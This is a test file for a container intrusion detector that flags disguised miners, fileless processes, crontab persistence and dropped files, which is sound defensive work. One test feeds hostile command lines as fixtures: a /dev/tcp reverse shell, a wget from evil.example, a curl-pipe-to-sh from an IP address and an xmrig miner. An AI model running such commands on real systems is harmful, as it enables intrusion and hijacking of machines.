import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  classifyDiff, classifyProcesses, dropCandidates, overall, parseDiff, parseTop, quarantineWorthy,
} from '../src/security/detect';
import { formatAlert, securityPrompt, SecurityIncident } from '../src/security';

// tokenradar_frontend, Dec 2026, as `docker top -eo pid,ppid,user,etimes,pcpu,rss,comm,args` showed it.
const COMPROMISED_TOP = `PID PPID USER ELAPSED %CPU RSS COMMAND COMMAND
2385 2360 root 2460000 0.4 56320 next-server next-server (v15.2.4)
2786849 2385 root 1315000 106.5 2732388 [kswapd0] [kswapd0]`;

// The same container's `docker diff` (trimmed).
const COMPROMISED_DIFF = `C /var
A /var/let
A /var/lrt
A /d53
C /tmp
A /tmp/let
A /tmp/lrt
A /let
C /etc
C /etc/crontabs
A /etc/crontabs/cron.update
D /etc/crontabs/root
A /etc/let
A /etc/lrt
C /app
A /app/3wRhTrnO`;

test('the real miner is caught: disguised as a kernel thread, quarantine-worthy', () => {
  const procs = parseTop(COMPROMISED_TOP);
  assert.equal(procs.length, 2);
  assert.equal(procs[1].args, '[kswapd0]');
  const findings = classifyProcesses(procs);
  assert.deepEqual(findings.map((f) => f.code), ['fake-kernel-thread']);
  assert.equal(findings[0].pid, 2786849);
  assert.ok(quarantineWorthy(findings));
});

test('a program running from memory is caught when host processes are visible', () => {
  const procs = parseTop(`PID PPID USER ELAPSED %CPU RSS COMMAND COMMAND
10 1 root 500 99 900000 x x --quiet`);
  const findings = classifyProcesses(procs, new Map([[10, '/memfd:/ (deleted)']]));
  assert.equal(findings[0].code, 'fileless-process');
});

test('miners, reverse shells, downloads by the web server and known attack addresses', () => {
  const procs = parseTop(`PID PPID USER ELAPSED %CPU RSS COMMAND COMMAND
1 0 node 9000 1 50000 node node server.js
20 1 node 30 0 2000 xmrig ./xmrig -o pool.example:3333
21 1 node 30 0 2000 sh sh -c bash -i >& /dev/tcp/1.2.3.4/4444 0>&1
22 1 node 5 0 2000 wget wget http://evil.example/x -O /tmp/x
23 1 node 5 0 2000 sh sh -c curl -s 45.196.97.119/a | sh`);
  const codes = classifyProcesses(procs).map((f) => f.code);
  assert.deepEqual(codes, ['miner-process', 'reverse-shell', 'network-tool-from-server', 'known-bad-address']);
});

test('ordinary apps stay quiet: start scripts, workers, a shell started by node', () => {
  const procs = parseTop(`PID PPID USER ELAPSED %CPU RSS COMMAND COMMAND
1 0 root 9000 0 3000 sh sh -c npm start
7 1 root 9000 2 90000 node node dist/app.js
30 7 root 2 0 2000 sh sh -c git rev-parse HEAD
40 1 www-data 9000 1 40000 php-fpm php-fpm: pool www
41 1 root 9000 0 9000 nginx nginx: master process nginx -g daemon off;
50 1 mysql 9000 3 480000 mysqld mysqld`);
  assert.deepEqual(classifyProcesses(procs), []);
});

test('the real drift is caught: crontab replaced, files dropped at /', () => {
  const findings = classifyDiff(parseDiff(COMPROMISED_DIFF));
  const persistence = findings.find((f) => f.code === 'persistence-file')!;
  assert.match(persistence.detail, /added \/etc\/crontabs\/cron.update/);
  assert.match(persistence.detail, /deleted \/etc\/crontabs\/root/);
  assert.deepEqual(persistence.paths, ['/etc/crontabs/cron.update']);
  const root = findings.find((f) => f.code === 'new-root-file')!;
  assert.deepEqual(root.paths, ['/d53', '/let']);
  assert.deepEqual(dropCandidates(parseDiff(COMPROMISED_DIFF)), ['/tmp/let', '/tmp/lrt']);
  assert.equal(overall(findings), 'high');
});

test('ordinary drift stays quiet: caches, logs, pid files, sessions', () => {
  const diff = parseDiff(`C /app
C /app/.next
A /app/.next/cache/images/abc
C /var/log
A /var/log/nginx/access.log
C /run
A /run/nginx.pid
C /tmp
A /tmp/sess_8f2a
C /var/www/html/storage/framework/views
A /var/www/html/storage/framework/views/1a2b.php`);
  assert.deepEqual(classifyDiff(diff), []);
  assert.equal(overall([]), null);
});

test('paths the operator allowed are ignored', () => {
  const diff = parseDiff('C /etc\nC /etc/crontabs\nA /etc/crontabs/app');
  assert.equal(classifyDiff(diff).length, 1);
  assert.deepEqual(classifyDiff(diff, ['/etc/crontabs']), []);
});

test('a lone medium signal stays medium; two different ones become high', () => {
  const lone = classifyDiff(parseDiff('A /seed.sql'));
  assert.equal(overall(lone), 'medium');
  assert.equal(overall([...lone, { code: 'sustained-cpu', severity: 'medium', title: '', detail: '' }]), 'high');
});

test('the alert and the fix prompt carry the findings, as valid short HTML', () => {
  const incident: SecurityIncident = {
    id: 'abc123', createdAt: '2026-12-02T09:00:00Z', server: 'vmi1', container: 'shop<web>', image: 'ghcr.io/me/shop:latest',
    severity: 'high', evidenceDir: '/var/backups/vigil/security/x',
    findings: [...classifyProcesses(parseTop(COMPROMISED_TOP)), ...classifyDiff(parseDiff(COMPROMISED_DIFF))],
  };
  const html = formatAlert(incident);
  assert.match(html, /Possible break-in/);
  assert.match(html, /shop&lt;web&gt;/);
  assert.match(html, /\[kswapd0\]/);
  assert.ok(html.length <= 4000);
  const prompt = securityPrompt(incident);
  assert.match(prompt, /npm audit/);
  assert.match(prompt, /read_only: true/);
  assert.match(prompt, /rotate/);
});
